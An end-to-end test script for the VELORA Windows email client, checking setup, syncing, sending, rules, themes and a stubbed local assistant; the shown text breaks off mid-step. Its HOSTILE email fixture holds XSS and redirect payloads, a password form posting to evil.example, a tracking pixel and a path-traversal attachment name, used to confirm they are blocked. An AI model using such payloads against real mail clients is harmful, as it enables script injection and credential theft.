/**
 * Drives the built application, not a browser copy of it: real window, real IPC, real SQLite, the
 * real Windows Credential Manager, and real IMAP and SMTP over TLS to servers on this computer.
 *
 *   pnpm e2e [--screenshots <dir>]
 *
 * Windows only, because it attaches to WebView2 through the DevTools protocol. Uses a temporary
 * profile and never touches the normal one.
 */
import assert from "node:assert/strict";
import { once } from "node:events";
import {
  existsSync,
  mkdirSync,
  readdirSync,
  readFileSync,
  writeFileSync,
} from "node:fs";
import { createServer as createWebServer } from "node:http";
import { createServer } from "node:net";
import { join, resolve } from "node:path";
import { setTimeout as sleep } from "node:timers/promises";
import {
  cleanUp,
  credentials,
  invoke,
  launch,
  PASSWORD,
  root,
  startServer,
  step,
} from "./app.mjs";

const flag = process.argv.indexOf("--screenshots");
const shots = flag === -1 ? null : resolve(process.argv[flag + 1]);
if (shots) mkdirSync(shots, { recursive: true });
const shot = async (page, name) => {
  if (!shots) return;
  await sleep(250);
  await page.screenshot({ path: join(shots, `${name}.png`) });
};

/** Repeats until the check passes, for things that happen on the server side. */
async function eventually(check, what) {
  for (let attempt = 0; attempt < 80; attempt += 1) {
    if (await check()) return;
    await sleep(125);
  }
  assert.fail(`did not happen: ${what}`);
}

const HOSTILE = [
  "From: Mallory <mallory@example.net>",
  "To: ann@localhost",
  "Subject: You have won",
  "Message-ID: <hostile@example.net>",
  "Date: Tue, 3 Mar 2026 09:00:00 +0000",
  "MIME-Version: 1.0",
  "Content-Type: multipart/related; boundary=b",
  "",
  "--b",
  "Content-Type: text/html; charset=utf-8",
  "",
  '<html><head><meta http-equiv="refresh" content="0;url=https://evil.example/"><base href="https://evil.example/"></head>',
  '<body onload="parent.hacked=1"><h1 id="headline">Claim your prize</h1>',
  '<script>parent.hacked=1; top.location="https://evil.example/"</script>',
  '<img src="cid:logo@x" id="logo"><img src="https://localhost:TRACKER/pixel.png"><img src=x onerror="parent.hacked=1">',
  '<form action="https://evil.example/"><input name="password"><button>Go</button></form>',
  '<a href="javascript:parent.hacked=1">one</a> <a href="mailto:prize@example.net?subject=Mine">Write to us</a>',
  '<iframe src="https://evil.example/"></iframe></body></html>',
  "--b",
  "Content-Type: image/png",
  "Content-Transfer-Encoding: base64",
  "Content-ID: <logo@x>",
  "",
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==",
  "--b",
  'Content-Type: application/x-msdownload; name="prize.exe"',
  'Content-Disposition: attachment; filename="../../prize.exe"',
  "",
  "MZ",
  "--b--",
  "",
].join("\r\n");

/** Stands in for a tracking server. Any connection at all counts as a leak. */
let trackerHits = 0;
const tracker = createServer((socket) => {
  trackerHits += 1;
  socket.on("error", () => undefined).destroy();
}).listen(0, "127.0.0.1");
await once(tracker, "listening");
const hostile = HOSTILE.replace("TRACKER", String(tracker.address().port));

/**
 * Stands in for a language model on this computer. It speaks the real protocol and gives prepared
 * answers, so this tests what VELORA does with them and not how clever a model is.
 */
const answers = [];
const asked = [];
const model = createWebServer((request, response) => {
  let body = "";
  request.on("data", (part) => (body += part));
  request.on("end", async () => {
    response.setHeader("Content-Type", "application/json");
    if (request.url === "/v1/models") {
      response.end(JSON.stringify({ data: [{ id: "prepared" }] }));
      return;
    }
    asked.push(JSON.parse(body));
    const next = (await answers.shift()) ?? { say: "I have no answer left." };
    const content = typeof next === "string" ? next : JSON.stringify(next);
    response.end(JSON.stringify({ choices: [{ message: { content } }] }));
  });
}).listen(0, "127.0.0.1");
await once(model, "listening");

const profile = join(root, "profile");
let ok = false;
let current;
try {
  const server = await startServer(40);
  const first = await launch(profile);
  const { page } = first;
  current = page;
  const row = (name) => page.getByRole("option", { name });

  await step("the Windows title bar maximizes and restores", async () => {
    const controls = page.getByRole("banner", { name: "Window controls" });
    await controls.getByRole("button", { name: "Minimize window" }).waitFor();
    await controls.getByRole("button", { name: "Close window" }).waitFor();
    await controls.getByRole("button", { name: "Maximize window" }).click();
    await controls.getByRole("button", { name: "Restore window" }).click();
    await controls.getByRole("button", { name: "Maximize window" }).waitFor();
  });

  await step("a clean install opens the setup", async () => {
    await page.getByRole("button", { name: "Connect your email" }).waitFor();
    assert.ok(existsSync(join(profile, "velora.sqlite3")));
    await shot(page, "01-welcome");
    await page.getByRole("button", { name: "Connect your email" }).click();
    await page.getByRole("button", { name: /^Other/ }).waitFor();
    await shot(page, "02-providers");
  });

  await step(
    "a wrong password is explained, the right one verified",
    async () => {
      await page.getByRole("button", { name: /^Other/ }).click();
      await page.getByLabel("Email address").fill("ann@localhost");
      await page.getByRole("button", { name: "Continue" }).click();
      await page.getByLabel("Incoming mail server").fill("localhost");
      await page.getByLabel("Outgoing mail server").fill("localhost");
      const ports = page.getByLabel("Port");
      await ports.nth(0).fill(String(server.ports.imap));
      await ports.nth(1).fill(String(server.ports.smtp));
      await page.getByLabel("Password").fill("wrong");
      await page.getByRole("button", { name: "Connect" }).click();
      await page
        .getByRole("alert")
        .getByText(/Incoming mail \(localhost\)/)
        .waitFor();
      await shot(page, "03-wrong-password");
      await page.getByLabel("Password").fill(PASSWORD);
      await page.getByRole("button", { name: "Connect" }).click();
      await page.getByRole("heading", { name: "You are connected" }).waitFor();
      await page.getByText("Incoming mail works").waitFor();
      await page.getByText("Outgoing mail works").waitFor();
      await page.getByText("Up to date").waitFor();
      await shot(page, "04-verified");
    },
  );

  await step("setup continues where it was left", async () => {
    await page.getByRole("button", { name: "Continue" }).click();
    await page.getByLabel("Your name").waitFor();
    await page.reload();
    await page
      .getByRole("heading", { name: "How should people see you?" })
      .waitFor();
  });

  await step("setup ends in the Command Centre", async () => {
    await page.getByLabel("Your name").fill("Ann Lee");
    await page.getByLabel("Signature").fill("Ann Lee\nReading Room");
    await shot(page, "05-identity");
    await page.getByRole("button", { name: "Continue" }).click();
    await page.getByText("Light", { exact: true }).click();
    await page.locator('html[data-theme="light"]').waitFor();
    await shot(page, "06-appearance");
    await page.getByRole("button", { name: "Continue" }).click();
    await page
      .getByRole("heading", { name: "How do you like to work?" })
      .waitFor();
    await shot(page, "06-workspace");
    await page.getByRole("button", { name: "Continue" }).click();
    await page.getByRole("button", { name: "Enter VELORA" }).waitFor();
    await shot(page, "06-complete");
    await page.getByRole("button", { name: "Enter VELORA" }).click();
    // Someone new is shown around first.
    const tour = page.locator(".tour-card");
    await tour.getByRole("heading", { name: "Welcome to VELORA" }).waitFor();
    await sleep(500);
    await shot(page, "06-tour-start");
    await tour.getByRole("button", { name: "Start" }).click();
    for (let stop = 1; ; stop += 1) {
      await sleep(500);
      await shot(page, `06-tour-${stop}`);
      if (await tour.getByRole("button", { name: "Done" }).isVisible()) break;
      await tour.getByRole("button", { name: "Next" }).click();
    }
    await tour.getByRole("button", { name: "Done" }).click();
    await tour.waitFor({ state: "detached" });
    // Notifications have a test of their own. Here they would only cover the screen.
    await invoke(page, "settings_update", { patch: { notifyMail: "none" } });
    const recent = page.getByRole("region", { name: "Recent messages" });
    await recent.getByRole("listitem").nth(5).waitFor();
    const chart = page.getByRole("img", { name: /^Messages per day/ });
    await chart.waitFor();
    // Its columns are drawn, and its labels do not reach into the next card.
    const drawn = await chart.evaluate((element) => {
      const box = element.getBoundingClientRect();
      const parts = [...element.querySelectorAll("span")].map((span) => ({
        column: span.className.includes("bg-chart-in"),
        box: span.getBoundingClientRect(),
      }));
      return {
        columns: parts.filter(
          ({ column, box }) => column && box.width > 2 && box.height > 2,
        ).length,
        outside: parts.filter(({ box: part }) => part.right > box.right + 12)
          .length,
      };
    });
    assert.ok(drawn.columns > 0, "the chart has no columns");
    assert.equal(drawn.outside, 0, "labels of the chart leave its card");
    await shot(page, "07-home");
    await page.keyboard.press("2");
    await page.getByRole("listbox", { name: "All inboxes" }).waitFor();
    await page.getByRole("option").first().waitFor();
    await shot(page, "07-inbox");
  });

  await step("the password is only in the credential store", async () => {
    assert.equal(credentials().length, 1);
    const { value } = await invoke(page, "accounts_list");
    assert.ok(!JSON.stringify(value).includes(PASSWORD));
    for (const name of readdirSync(profile).filter((name) =>
      name.startsWith("velora.sqlite3"),
    )) {
      assert.ok(!readFileSync(join(profile, name)).includes(PASSWORD), name);
    }
  });

  await step("new mail arrives by itself", async () => {
    await server.ask({ do: "deliver", raw: hostile });
    await row(/You have won/).waitFor();
  });

  await step(
    "hostile HTML is shown without scripts, remote content or navigation",
    async () => {
      const before = page.url();
      await row(/You have won/).click();
      const frame = page.frameLocator('iframe[title="Message text"]');
      await frame.getByText("Claim your prize").waitFor();
      await sleep(500);
      assert.equal(await page.evaluate(() => window.hacked), undefined);
      assert.equal(page.url(), before);
      assert.equal(
        await frame
          .locator(
            "script, form, input, iframe, meta[http-equiv=refresh], body meta",
          )
          .count(),
        0,
      );
      assert.equal(trackerHits, 0);
      const inside = await page
        .locator('iframe[title="Message text"]')
        .elementHandle()
        .then((element) => element.contentFrame());
      // Scripts cannot run in there. Even if one did, as this one does with the help of the
      // debugger, the core would not listen to it.
      const origin = await inside.evaluate(() => {
        const patch = { undoSendSeconds: 15 };
        void window.__TAURI_INTERNALS__?.invoke?.("settings_update", { patch });
        return window.origin;
      });
      assert.equal(origin, "null");
      await sleep(1000);
      const { value: settings } = await invoke(page, "settings_get");
      assert.equal(settings.undoSendSeconds, 8);
      const logo = frame.locator("img").first();
      assert.equal(await logo.evaluate((image) => image.naturalWidth), 1);
      const reach = await page
        .locator('iframe[title="Message text"]')
        .evaluate((element) => element.contentDocument === null);
      assert.ok(reach, "the message shares an origin with the interface");
      await page.getByText("Images on other servers are blocked").waitFor();
      await page.getByRole("button", { name: /^Save prize.exe/ }).waitFor();
      await shot(page, "08-hostile");
    },
  );

  await step("remote images load only when asked for", async () => {
    await page.getByRole("button", { name: "Show images" }).click();
    await eventually(() => trackerHits > 0, "a request for the image");
  });

  await step("a mail link starts a message and no browser", async () => {
    await page
      .frameLocator('iframe[title="Message text"]')
      .getByText("Write to us")
      .click();
    const panel = page.getByRole("dialog", { name: "New message" });
    await panel.getByLabel("Subject").waitFor();
    assert.equal(await panel.getByLabel("Subject").inputValue(), "Mine");
    await panel.getByText("prize@example.net").waitFor();
    await panel.getByRole("button", { name: "Delete draft" }).click();
    await panel.getByRole("button", { name: "Delete", exact: true }).click();
    await panel.waitFor({ state: "detached" });
  });

  await step("reading, starring and archiving reach the server", async () => {
    const inbox = () => server.ask({ do: "folder", name: "INBOX" });
    const won = (messages) =>
      messages.find((message) => message.raw.includes("You have won"));
    await page.getByRole("button", { name: "Star", exact: true }).click();
    await eventually(async () => {
      const flags = won(await inbox())?.flags ?? [];
      return flags.includes("\\Seen") && flags.includes("\\Flagged");
    }, "read and starred on the server");
    await page.getByRole("listbox").focus();
    await page.keyboard.press("e");
    await row(/You have won/).waitFor({ state: "detached" });
    await eventually(async () => {
      const archive = await server.ask({ do: "folder", name: "Archive" });
      return won(archive) && !won(await inbox());
    }, "archived on the server");
  });

  await step("a message is written, sent once and kept in Sent", async () => {
    await page.getByRole("listbox").focus();
    await page.keyboard.press("c");
    const panel = page.getByRole("dialog", { name: "New message" });
    await panel.getByLabel("To").fill("sam@example.org");
    await panel.getByLabel("To").press("Enter");
    const text = panel.getByRole("textbox", { name: "Message" });
    await text.waitFor();
    await panel.getByLabel("Subject").fill("Grüße aus Wien");
    // From the subject straight into the text, above the signature.
    await page.keyboard.press("Tab");
    await text.and(page.locator(":focus")).waitFor();
    await page.keyboard.type("Hello Sam, ");
    await page.keyboard.press("Control+b");
    await page.keyboard.type("this matters");
    await panel
      .getByRole("button", { name: "Send", exact: true })
      .locator("svg.send-plane")
      .waitFor();
    await shot(page, "09-compose");
    await panel.getByRole("button", { name: "Send", exact: true }).click();
    await panel.waitFor({ state: "detached" });
    await page.getByText("Message sent.").waitFor();
    const sent = await server.ask({ do: "sent" });
    assert.equal(sent.length, 1);
    assert.deepEqual(sent[0].to, ["sam@example.org"]);
    const raw = sent[0].raw.replaceAll("=\r\n", "");
    assert.match(raw, /^To: <?sam@example\.org>?\r$/m);
    assert.match(
      raw,
      /<p style=3D"margin:0">Hello Sam, <strong>this matters<\/strong><\/p>/,
    );
    assert.match(raw, /Reading Room/);
    await eventually(
      async () =>
        (await server.ask({ do: "folder", name: "Sent" })).length === 1,
      "a copy in Sent",
    );
  });

  await step(
    "a refused message stays in the outbox with the reason",
    async () => {
      await server.ask({ do: "reject", address: "nobody@example.org" });
      await page.keyboard.press("c");
      const panel = page.getByRole("dialog", { name: "New message" });
      await panel.getByLabel("To").fill("nobody@example.org");
      await panel.getByLabel("Subject").fill("Lost");
      await panel.getByRole("button", { name: "Send", exact: true }).click();
      await page.getByRole("button", { name: "Drafts, 1 not sent" }).click();
      await page.getByText(/^Not sent\./).waitFor();
      await shot(page, "10-outbox");
      await page.getByRole("button", { name: "Delete" }).click();
      await page
        .getByRole("dialog")
        .getByRole("button", { name: "Delete" })
        .click();
      await page.getByText("No drafts").waitFor();
    },
  );

  await step(
    "sidebar search focuses the field and filters are optional",
    async () => {
      await page.getByRole("button", { name: "Search all mail" }).click();
      const field = page.getByRole("searchbox", { name: "Search All mail" });
      await field.and(page.locator(":focus")).waitFor();
      await shot(page, "11-sidebar-search");
      const filters = page.getByRole("form", { name: "Search filters" });
      assert.equal(await filters.count(), 0);
      await page.getByRole("button", { name: "Search filters" }).click();
      await filters.getByLabel("From", { exact: true }).fill("jonas");
      await page.keyboard.press("Escape");
      await filters.waitFor({ state: "hidden" });
      assert.equal(await field.inputValue(), "from:jonas");
    },
  );

  await step("search finds words inside messages", async () => {
    await page.getByRole("button", { name: /^All inboxes/ }).click();
    await page.getByRole("option").nth(5).waitFor();
    await page.keyboard.press("/");
    await page.getByRole("searchbox").and(page.locator(":focus")).waitFor();
    await page.keyboard.type("message 17 from:jonas");
    await eventually(
      async () => (await page.getByRole("option").count()) === 1,
      "one match",
    );
    await shot(page, "11-search");
    await page.keyboard.press("Escape");
    await page.keyboard.press("Escape");
    await page.getByRole("option").nth(5).waitFor();
  });

  await step(
    "works without a connection and catches up afterwards",
    async () => {
      await server.ask({ do: "offline", on: true });
      await invoke(page, "sync_now", { account: null });
      await page.getByRole("option").nth(3).click();
      await page.getByRole("button", { name: "Move to trash" }).click();
      await page.getByText("Moved to trash.").waitFor();
      await server.ask({ do: "offline", on: false });
      await invoke(page, "sync_now", { account: null });
      await eventually(
        async () =>
          (await server.ask({ do: "folder", name: "Trash" })).length === 1,
        "the deletion on the server",
      );
    },
  );

  await step("a reminder, a snooze and a scheduled message wait", async () => {
    await page.keyboard.press("2");
    await page.getByRole("option").nth(4).click();
    await page.getByRole("article").waitFor();
    await page.getByRole("listbox").focus();
    await page.keyboard.press("h");
    await page.getByRole("menuitem", { name: /^In a week/ }).click();
    await page.getByText(/^You will be reminded/).waitFor();
    await page.getByRole("listbox").focus();
    await page.keyboard.press("j");
    await page.keyboard.press("b");
    await page.getByRole("menuitem", { name: /^Tomorrow morning/ }).click();
    await page.getByText(/^Snoozed until/).waitFor();

    await page.keyboard.press("c");
    const panel = page.getByRole("dialog", { name: "New message" });
    await panel.getByLabel("To").fill("sam@example.org");
    await panel.getByLabel("Subject").fill("Later");
    await panel.getByRole("button", { name: "Send later" }).click();
    await page.getByRole("menuitem", { name: /^Tomorrow morning/ }).click();
    await panel.waitFor({ state: "detached" });
    await page.getByRole("button", { name: "Scheduled, 1 waiting" }).click();
    await page.getByText(/These messages wait on this computer/).waitFor();
    await shot(page, "12-scheduled");
    // Nothing may have left yet.
    const sent = await server.ask({ do: "sent" });
    assert.ok(!sent.some(({ raw }) => raw.includes("Subject: Later")));
  });

  await step("a rule sorts what arrives next, and says so", async () => {
    await page.getByRole("button", { name: "More", exact: true }).click();
    await page.getByRole("button", { name: "Rules" }).click();
    await page.getByRole("button", { name: "New rule" }).click();
    const dialog = page.getByRole("dialog", { name: "New rule" });
    await dialog.getByLabel("Name").fill("Prizes");
    await dialog.getByLabel("Words").fill("mallory");
    await dialog.getByLabel("Action", { exact: true }).click();
    await shot(page, "12-rule-choices");
    await page.getByRole("menuitemcheckbox", { name: "Star" }).click();
    await dialog.getByRole("button", { name: "Test" }).click();
    await dialog.getByText(/would match/).waitFor();
    await shot(page, "12-rule");
    await dialog.getByRole("button", { name: "Save rule" }).click();
    await server.ask({
      do: "deliver",
      raw: hostile
        .replace("You have won", "Second prize")
        .replace("hostile@", "second@"),
    });
    await page.getByText(/^Prizes:/).waitFor();
    await page.getByText("Second prize").waitFor();
    await shot(page, "12-rules");
  });

  await step(
    "what looks like spam is grouped, explained and corrected",
    async () => {
      await server.ask({
        do: "deliver",
        raw: hostile
          .replace("You have won", "Claim your prize")
          .replace("hostile@", "third@"),
      });
      const places = page.getByRole("navigation", { name: "Main" });
      await places.getByRole("button", { name: "Spam" }).click();
      await page.getByText(/in your inboxes looks? like spam/).waitFor();
      await page.getByRole("button", { name: "Show", exact: true }).click();
      const list = page.getByRole("listbox", { name: "Spam in your inboxes" });
      await list.getByRole("option", { name: /Claim your prize/ }).click();
      const notice = page.getByText(/A stranger writes “claim your prize”/);
      await notice.waitFor();
      await shot(page, "26-spam");
      await page.getByRole("button", { name: "Not spam" }).click();
      await notice.waitFor({ state: "detached" });
      await places.getByRole("button", { name: /^All inboxes/ }).click();
      const kinds = page.getByRole("group", { name: "Kinds of mail" });
      await kinds.getByRole("button", { name: "More" }).click();
      await shot(page, "26-kinds");
      await page.keyboard.press("Escape");
    },
  );

  await step("rejects invalid input in Rust", async () => {
    const width = await invoke(page, "settings_update", {
      patch: { messageListWidth: 5 },
    });
    assert.equal(width.error.code, "validation");
    assert.ok(
      (await invoke(page, "settings_update", { patch: { nonsense: true } }))
        .error,
    );
    assert.equal(
      (await invoke(page, "message_open", { id: "../x" })).error.code,
      "notFound",
    );
  });

  await step(
    "denies commands that are not in the capability file",
    async () => {
      const denied = [
        "plugin:window|destroy",
        "plugin:window|set_decorations",
        "plugin:event|emit",
        "plugin:webview|create_webview_window",
        "plugin:dialog|open",
        "plugin:dialog|save",
        "plugin:opener|open_url",
        "plugin:opener|open_path",
        "plugin:notification|notify",
        "plugin:autostart|enable",
        "plugin:updater|check",
      ];
      for (const command of denied) {
        const { error } = await invoke(page, command, {});
        assert.match(String(error), /not allowed|not found/i, command);
      }
    },
  );

  await step("blocks remote requests, new windows and navigation", async () => {
    const before = page.url();
    const blocked = await page.evaluate(() =>
      fetch("https://example.com").then(
        () => false,
        () => true,
      ),
    );
    assert.ok(blocked);
    await page.evaluate(() => {
      window.open("file:///C:/Windows/System32/calc.exe");
      location.href = "https://example.com";
    });
    await sleep(800);
    assert.equal(page.url(), before);
    assert.equal(page.context().pages().length, 1);
    // The refusals above are logged as errors by design.
    first.problems.length = 0;
  });

  await step("every screen opens, in light and dark", async () => {
    await page.keyboard.press("Control+,");
    await shot(page, "12-settings-light");
    const main = page.getByRole("navigation", { name: "Main" });
    const places = async (theme) => {
      for (const [name, heading] of [
        ["Command Centre", /^Good /],
        ["Follow-ups", "Follow-ups"],
        ["Attachments", "Attachments"],
        ["People", "People"],
        ["Newsletters", "Newsletters"],
        ["Timeline", "Timeline"],
        ["Account diagnostics", "Account diagnostics"],
      ]) {
        await main.getByRole("button", { name }).click();
        await page.getByRole("heading", { name: heading, level: 1 }).waitFor();
        const id = name.toLowerCase().replaceAll(" ", "-");
        await shot(page, `20-${id}-${theme}`);
      }
      await main.getByRole("button", { name: "People" }).click();
      await page.getByRole("button", { name: /^Mallory/ }).click();
      await page.getByRole("heading", { name: "At a glance" }).waitFor();
      await shot(page, `20-person-${theme}`);
    };
    await places("light");
    await page.keyboard.press("Control+,");
    await page.getByText("Dark", { exact: true }).click();
    await page.locator('html[data-theme="dark"]').waitFor();
    await page.getByText("Compact", { exact: true }).click();
    await places("dark");
    await page.keyboard.press("Control+,");
    const settings = page.getByRole("navigation", { name: "Settings" });
    for (const name of [
      "Accounts",
      "Workspace",
      "Notifications",
      "Shortcuts",
      "Labels",
      "Assistant",
      "Encryption and privacy",
      "Storage and backup",
      "Legal",
      "About",
    ]) {
      await settings.getByRole("button", { name }).click();
      await page.getByRole("heading", { name, level: 1 }).waitFor();
      await shot(page, `13-${name.toLowerCase().replaceAll(" ", "-")}`);
    }
    await settings.getByRole("button", { name: "Legal" }).click();
    await page.getByRole("button", { name: /^Privacy notice/ }).click();
    await page.getByText("This is a draft.").waitFor();
    await shot(page, "13-legal-privacy");
    await page.getByRole("button", { name: "All documents" }).click();
    await page.getByRole("button", { name: /^Open-source licences/ }).click();
    await page.getByRole("searchbox").fill("tokio");
    await page.getByRole("button", { name: /^tokio\s*1/ }).click();
    await page.getByText(/Permission is hereby granted/).waitFor();
    await shot(page, "13-legal-licences");
    await settings.getByRole("button", { name: "Storage and backup" }).click();
    await page.getByRole("button", { name: "Check", exact: true }).click();
    await page.getByText("No problems found.").waitFor();
    await main.getByRole("button", { name: "People" }).click();
    await page.getByRole("button", { name: "New contact" }).click();
    await page.getByLabel("Name").fill("Sam Roe");
    await page.getByLabel(/^Email addresses/).fill("sam@example.org");
    await page.getByRole("button", { name: "Save" }).click();
    await page.getByRole("button", { name: "Write to Sam Roe" }).waitFor();
    await shot(page, "14-people");
  });

  await step("changes the layout and reads in the dark", async () => {
    await page.getByRole("button", { name: /^All inboxes/ }).click();
    await page.getByRole("separator").focus();
    await page.keyboard.press("ArrowRight");
    await page.keyboard.press("j");
    await page.getByRole("article").waitFor();
    await shot(page, "15-reader-dark");
    await page.keyboard.press("Control+k");
    await page.keyboard.type("mail");
    await shot(page, "16-palette");
    await page.keyboard.press("Escape");
  });

  await step(
    "styled mail keeps its look and follows the dark theme",
    async () => {
      const html = (subject, body) =>
        [
          "From: Garden News <news@garden.example>",
          "To: ann@localhost",
          `Subject: ${subject}`,
          `Message-ID: <${subject.replaceAll(" ", "-")}@garden.example>`,
          `Date: ${new Date().toUTCString()}`,
          "MIME-Version: 1.0",
          "Content-Type: text/html; charset=utf-8",
          "",
          body,
          "",
        ].join("\r\n");
      const styles =
        ".card{background:#ffffff;border-radius:12px;padding:28px;max-width:520px;margin:24px auto}.button{display:inline-block;background:#1f6b3f;color:#ffffff;padding:12px 22px;border-radius:8px;text-decoration:none}.hidden{display:none}h1{color:#1f3d2b}@media (prefers-color-scheme: dark){.card{background:#ff0000}}";
      await server.ask({
        do: "deliver",
        raw: html(
          "Spring in the garden",
          `<html><head><title>Not for reading</title><style>${styles}</style></head><body style="margin:0;background-color:#eef3ee;font-family:Georgia,serif"><div class="hidden">Preheader</div><div class="card"><h1>Spring in the garden</h1><p>The first seeds can go out now. Keep a fleece ready for cold nights.</p>${"<p>Water in the morning.</p>".repeat(12)}<img src="https://garden.example/a.jpg" width="460" height="160" alt="Tulips in a row"><p><a class="button" href="https://garden.example/">Read more</a></p></div></body></html>`,
        ),
      });
      await server.ask({
        do: "deliver",
        raw: html(
          "Only a picture",
          '<body><a href="https://garden.example/"><img src="https://garden.example/b.jpg" width="600" height="700"></a></body>',
        ),
      });
      const frame = page.frameLocator('iframe[title="Message text"]');
      const look = () =>
        frame.locator("body").evaluate((body) => ({
          filter: getComputedStyle(body.parentElement).filter,
          card: getComputedStyle(body.querySelector(".card")).backgroundColor,
          hidden: getComputedStyle(body.querySelector(".hidden")).display,
          text: body.innerText,
        }));
      await page.getByRole("option", { name: /Spring in the garden/ }).click();
      await frame
        .getByRole("heading", { name: "Spring in the garden" })
        .waitFor();
      const dark = await look();
      assert.match(dark.filter, /invert/);
      assert.equal(dark.card, "rgb(255, 255, 255)");
      assert.equal(dark.hidden, "none");
      assert.doesNotMatch(dark.text, /Not for reading/);
      await sleep(600);
      await shot(page, "27-styled-dark");
      await page
        .getByRole("button", { name: "Show this message light" })
        .click();
      await frame
        .getByRole("heading", { name: "Spring in the garden" })
        .waitFor();
      assert.equal((await look()).filter, "none");
      await sleep(600);
      await shot(page, "27-styled-original");
      await page.getByRole("option", { name: /Only a picture/ }).click();
      await page.getByText("This message consists of images").waitFor();
      await sleep(600);
      await shot(page, "27-images-only");
    },
  );

  await step("an answer is written below its message", async () => {
    await page.getByRole("option", { name: /Spring in the garden/ }).click();
    const article = page.getByRole("article");
    await article.locator("iframe").waitFor();
    await sleep(600);
    for (const name of ["Reply", "Reply to all", "Forward"])
      await article.getByRole("button", { name, exact: true }).waitFor();
    await shot(page, "28-answer-buttons");
    const answer = article.getByRole("region", { name: "Your answer" });
    const text = answer.getByRole("textbox", { name: "Message" });
    await article.getByRole("button", { name: "Reply", exact: true }).click();
    // The cursor is in the text at once.
    await text.and(page.locator(":focus")).waitFor();
    await page.keyboard.type("Thank you, I will wait a week.");
    await sleep(300);
    await shot(page, "28-answer");
    const message = await article.locator("iframe").boundingBox();
    const below = await answer.boundingBox();
    assert.ok(below.y >= message.y + message.height, "it is not below");
    assert.ok(message.height > 100, "the message cannot be read");
    assert.equal(await page.getByRole("dialog").count(), 0);

    await page.setViewportSize({ width: 900, height: 600 });
    await sleep(300);
    await shot(page, "28-answer-small");
    const send = answer.getByRole("button", { name: "Send", exact: true });
    for (const one of [
      send,
      answer.getByRole("button", { name: "Delete draft" }),
    ]) {
      const box = await one.boundingBox();
      assert.ok(
        box.y + box.height < 600 && box.x + box.width < 900,
        "a button is out of sight",
      );
    }
    await page.setViewportSize({ width: 1280, height: 820 });

    // Into a window and on, at the same words.
    await answer.getByRole("button", { name: "Open in a window" }).click();
    const panel = page.getByRole("dialog", { name: "New message" });
    await panel.getByText("Thank you, I will wait a week.").waitFor();
    await panel.getByRole("button", { name: "Save and close" }).click();
    await panel.waitFor({ state: "detached" });
    await shot(page, "28-answer-draft");
    await article.getByRole("button", { name: "Continue writing" }).click();
    await text.getByText("Thank you, I will wait a week.").waitFor();
    await send.click();
    await answer.waitFor({ state: "hidden" });
    await eventually(
      async () =>
        (await server.ask({ do: "sent" })).some((mail) =>
          mail.to.includes("news@garden.example"),
        ),
      "the answer is sent",
    );
    await article
      .getByRole("list", { name: "Newer messages" })
      .waitFor({ timeout: 20000 });
    await shot(page, "28-answered");
  });

  await step("only the places in the sidebar scroll", async () => {
    const main = page.getByRole("navigation", { name: "Main" });
    const fixed = [
      main.getByRole("button", { name: "Write" }),
      main.getByRole("button", { name: "Settings" }),
    ];
    const places = () =>
      Promise.all(fixed.map(async (one) => (await one.boundingBox()).y));
    for (const width of [1280, 820]) {
      await page.setViewportSize({ width, height: 560 });
      // Below 900 pixels the sidebar is replaced by its narrow form.
      await page
        .locator(width < 900 ? "nav[data-rail]" : "nav:not([data-rail])")
        .and(main)
        .waitFor();
      const before = await places();
      assert.ok(before[1] < 560, "the settings are out of sight");
      const last = main.getByRole("button", { name: /^ann@localhost/ });
      await last.first().scrollIntoViewIfNeeded();
      assert.deepEqual(await places(), before);
      assert.equal(await main.evaluate((nav) => nav.scrollTop), 0);
      await shot(page, `21-sidebar-${width}`);
    }
    await page.setViewportSize({ width: 1280, height: 820 });
  });

  await step("the assistant is connected and tested", async () => {
    await page.keyboard.press("Control+,");
    await page
      .getByRole("navigation", { name: "Settings" })
      .getByRole("button", { name: "Assistant" })
      .click();
    await page.getByText("External service", { exact: true }).click();
    await page.getByRole("button", { name: "Get a key" }).waitFor();
    await shot(page, "22-assistant-external");
    await page.getByText("On this computer", { exact: true }).click();
    await page
      .getByLabel("Address")
      .fill(`http://127.0.0.1:${model.address().port}/v1`);
    await page.getByLabel("Address").press("Tab");
    await page.getByRole("button", { name: "List models" }).click();
    await page.getByRole("button", { name: "prepared", exact: true }).click();
    answers.push("ready");
    await page.getByRole("button", { name: "Test the connection" }).click();
    await page.getByText("prepared answered. It is ready to use.").waitFor();
    await shot(page, "22-assistant-local");
  });

  await step("an email is generated from its purpose", async () => {
    await page
      .getByRole("navigation", { name: "Main" })
      .getByRole("button", { name: "Command Centre" })
      .click();
    await page.getByRole("button", { name: "Generate", exact: true }).click();
    const form = page.getByRole("dialog", { name: "Generate an email" });
    await form
      .getByLabel("What is the email for?")
      .fill("Ask the landlord to repair the heating");
    answers.push("Subject: Broken heating\n\nDear landlord,\nit is cold.");
    await form.getByRole("button", { name: "Generate", exact: true }).click();
    await form.getByText("Broken heating").waitFor();
    await shot(page, "23-generate");
    await form.getByRole("button", { name: "Use this email" }).click();
    const panel = page.getByRole("dialog", { name: "New message" });
    await panel.getByText("it is cold.").waitFor();
    assert.equal(
      await panel.getByLabel("Subject").inputValue(),
      "Broken heating",
    );
    await shot(page, "23-generated-draft");
    await panel.getByRole("button", { name: "Delete draft" }).click();
    await panel.getByRole("button", { name: "Delete", exact: true }).click();
    await panel.waitFor({ state: "detached" });
  });

  await step(
    "the chat works on real mail, and sends after a click",
    async () => {
      const before = (await server.ask({ do: "sent" })).length;
      await page.keyboard.press("q");
      const chat = page.getByRole("complementary", { name: "Ask VELORA" });
      await chat.getByRole("heading", { name: "How can I help?" }).waitFor();
      const submit = chat.getByRole("button", {
        name: "Send to the assistant",
      });
      await submit.locator("svg.send-plane").waitFor();
      assert.ok(await submit.isDisabled());
      await shot(page, "24-chat-empty");
      const first = Promise.withResolvers();
      answers.push(
        first.promise,
        { do: [{ use: "read_mail", with: { message: "m1" } }] },
        {
          say: "I found [m1]. I can archive it and tell Sam.",
          do: [
            {
              use: "act_on_mail",
              with: { messages: ["m1"], action: "archive" },
            },
            {
              use: "send_mail",
              with: {
                to: ["sam@example.org"],
                subject: "Message 17",
                text: "Dear Sam,\nit is in the archive.",
              },
            },
          ],
        },
        { say: "Both are done." },
      );
      await chat
        .getByRole("textbox", { name: "Your message" })
        .fill("Archive message 17 from Jonas and tell Sam");
      assert.ok(await submit.isEnabled());
      await submit.hover();
      await shot(page, "24-send-ready");
      await submit.click();
      const active = chat.locator(".agent-input[data-active]");
      await active.waitFor();
